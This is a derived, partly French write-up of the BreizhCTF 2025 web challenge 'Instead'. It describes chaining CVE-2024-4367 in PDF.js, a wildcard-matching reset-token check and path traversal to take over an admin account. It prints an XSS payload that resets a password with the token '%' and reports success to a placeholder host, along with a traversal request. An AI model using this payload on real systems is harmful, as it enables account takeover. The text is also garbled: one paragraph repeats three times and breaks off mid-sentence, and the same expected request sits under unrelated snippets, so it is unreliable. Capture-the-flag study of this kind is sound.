# Instead

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0C09612522FF42DE`
> Repository: BreizhCTF/breizhctf-2025
> Original path: web/instead/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/web/instead/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

Le challenge se résout en découvrant et utilisant une suite de vulnérabilités/mauvaises configurations qui chainées les unes avec les autres permettent de RCE :

## Concept

Le challenge se résout en découvrant et utilisant une suite de vulnérabilités/mauvaises configurations qui chainées les unes avec les autres permettent de RCE :

## Objective

Reproduce the documented solution for Instead and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Phases

### exploitation: Exploitation

La description du challenge ne nous indique rien de très intéressant, mais nous disposons du code source de l'application WEB. Maintenant que nous savons qu'il est possible d'utiliser la CVE-2024-4367 dans PDF.js afin d'exécuter du javascript (on peut utiliser des tools publiques pour générer le pdf ou le faire soit même en suivant les articles présentant la vulnérabilité), que nous avons moyen de faire visiter n'importe quelle route de l'application à notre bot et que nous avons la possibilité

```javascript
// Code vulnerable lors du check du token de reset-password en raison d'un like trop permissif
const user = await this.findOne({
      where: {
        username,
        resetToken: { [Op.like]: providedToken },
        resetTokenExpiration: { [Op.gte]: new Date() }
      }
});
```

**Expected:** GET /user/report/id_admin_user%2f..%2f..%2fcv%2fid_du_pdf HTTP/1.1

### exploitation: Exploitation (command 2)

La description du challenge ne nous indique rien de très intéressant, mais nous disposons du code source de l'application WEB. Maintenant que nous savons qu'il est possible d'utiliser la CVE-2024-4367 dans PDF.js afin d'exécuter du javascript (on peut utiliser des tools publiques pour générer le pdf ou le faire soit même en suivant les articles présentant la vulnérabilité), que nous avons moyen de faire visiter n'importe quelle route de l'application à notre bot et que nous avons la possibilité

```javascript
fetch('/profile/reset-password',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},credentials:'include',body:'newPassword='+encodeURIComponent('Pwned!')+'&resetToken=%'}).then(r=>{if(r.ok){document.location='https://yoursite?d=PasswordChanged';}});
```

**Expected:** GET /user/report/id_admin_user%2f..%2f..%2fcv%2fid_du_pdf HTTP/1.1

### exploitation: Exploitation (command 3)

La description du challenge ne nous indique rien de très intéressant, mais nous disposons du code source de l'application WEB. Maintenant que nous savons qu'il est possible d'utiliser la CVE-2024-4367 dans PDF.js afin d'exécuter du javascript (on peut utiliser des tools publiques pour générer le pdf ou le faire soit même en suivant les articles présentant la vulnérabilité), que nous avons moyen de faire visiter n'importe quelle route de l'application à notre bot et que nous avons la possibilité

```javascript
const id = req.params.id;
  if (!/^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/i.test(id)) { //CSPT ici
    return res.status(400).json({ error: 'L\'ID doit être un UUIDv4.' });
}
```

**Expected:** GET /user/report/id_admin_user%2f..%2f..%2fcv%2fid_du_pdf HTTP/1.1

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `web/instead/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/web/instead/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
